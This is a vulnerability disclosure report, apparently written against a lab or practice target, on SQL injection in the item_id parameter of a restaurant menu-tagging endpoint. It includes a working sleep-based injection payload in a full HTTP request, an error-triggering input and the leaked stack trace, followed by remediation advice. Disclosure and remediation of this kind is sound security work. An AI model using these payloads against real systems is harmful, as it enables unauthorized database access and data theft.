## Title
Zomato for Business - Error-Based and Time-Based Blind SQL Injection in Menu Item Tagging (`item_id` POST Parameter)

## Description
**Affected URL:** https://menu.pwnedbox.site/index.php

A SQL Injection vulnerability exists in the integer `item_id` POST parameter of the **Add Tags to Menu Item** endpoint (`POST /index.php`, `method=add_menu_item_tags`) on `menu.pwnedbox.site`. When a restaurant manager adds tags to a menu item, the backend interpolates the unquoted `item_id` parameter directly into a MariaDB `SELECT` query (`SELECT * FROM l...`) inside `/opt/lampp/htdocs/subdomains/menu/index.php` (line `99`) without parameterization or integer casting. Appending a single quote (`1'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the internal query structure (`AND res_id = 1111`) and filesystem path, and injecting a subquery-based timing payload (`11%20and%20(select(0)from(select(sleep(10)))a)--%20wxyw`) confirms arbitrary SQL execution by delaying the server response by `10,382` milliseconds (`~10.4` seconds).

## Steps to Reproduce
1. Log in to `https://menu.pwnedbox.site/` (`Burger Palace`, `res_id: 1111`) and navigate to **Menu Management**.
2. Under **Add Tags to Menu Item**, enter `1'` into the **item_id** field, select a tag (e.g., `bestseller`), and click **Add Tags**.
3. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned at `https://menu.pwnedbox.site/index.php`, exposing `/opt/lampp/htdocs/subdomains/menu/index.php` on line `99`.
4. Capture the `POST /index.php` (`method=add_menu_item_tags`) request in Burp Suite Repeater and replace the `item_id` parameter value with a time-based blind SQL injection payload: `method=add_menu_item_tags&res_id=1111&menu_id=11&item_id=11%20and%20(select(0)from(select(sleep(10)))a)--%20wxyw&new_tags%5B%5D=gluten-free`.
5. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,382 millis` (`cfOrigin;dur=10370` ms) to return, confirming arbitrary SQL execution on the database backend.

## POC (Proof of Concept)
**Target Endpoint:** `https://menu.pwnedbox.site/index.php`

**Error-Based Trigger Input (`item_id` parameter):**
```text
1'
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near '' AND res_id = 1111' at line 1 in /opt/lampp/htdocs/subdomains/menu/index.php:99 Stack trace: #0 /opt/lampp/htdocs/subdomains/menu/index.php(99): mysqli_query(Object(mysqli), 'SELECT * FROM l...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/menu/index.php on line 99
```

**Time-Based Blind SQLi HTTP Request:**
```http
POST /index.php HTTP/2
Host: menu.pwnedbox.site
Content-Type: application/x-www-form-urlencoded
Content-Length: 139

method=add_menu_item_tags&res_id=1111&menu_id=11&item_id=11%20and%20(select(0)from(select(sleep(10)))a)--%20wxyw&new_tags%5B%5D=gluten-free
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=4,cfOrigin;dur=10370
```
*(Total response time: `10,382` milliseconds)*

**Visual Evidence:**
- Zomato for Business **Menu Management** portal (`menu.pwnedbox.site`) submitting `1'` in **item_id** under **Add Tags to Menu Item**.
  <img width="1895" height="942" alt="image" src="https://github.com/user-attachments/assets/46149f6f-89c0-4f6a-ae13-ae33e2550a03" /><br><br>

- Browser error response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/menu/index.php:99`.
  <img width="1832" height="161" alt="image" src="https://github.com/user-attachments/assets/4680f9b3-2ba3-4316-a48e-66dc3ebdbf7d" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with `sleep(10)` injected into `item_id` and recording a `10,382 millis` (`10.4s`) server delay.
  <img width="1912" height="894" alt="image" src="https://github.com/user-attachments/assets/e3c2fb93-3d89-42f4-ba89-747e029be5af" /><br>


## Impact
Because untrusted numeric input in the `item_id` parameter (alongside `res_id` and `menu_id`) is concatenated directly into backend SQL queries:
- **Unauthorized Database Exfiltration:** Attackers can extract all data from the MariaDB database—including restaurant partner credentials, customer order histories, payment details, and internal tables—using error-based or time-based blind SQL injection techniques.
- **Cross-Tenant Data Tampering (IDOR + SQLi):** Because `res_id`, `menu_id`, and `item_id` are directly injectable and unverified against session ownership, attackers can modify menu items across arbitrary restaurants or leverage file-write primitives (`INTO OUTFILE`) against `/opt/lampp/htdocs/`.

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/menu/index.php` (line `99`) to use `mysqli_prepare()` or PDO prepared statements with bound integer parameters (`mysqli_stmt_bind_param($stmt, "iii", $item_id,$menu_id, $res_id)`) rather than concatenating `$_POST` values into the SQL string.
2. **Enforce Strict Integer Type Casting & Ownership Checks:** Validate `item_id`, `menu_id`, and `res_id` with `FILTER_VALIDATE_INT` and verify that the authenticated restaurant session owns the target `res_id` before executing any query.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never exposed to users.
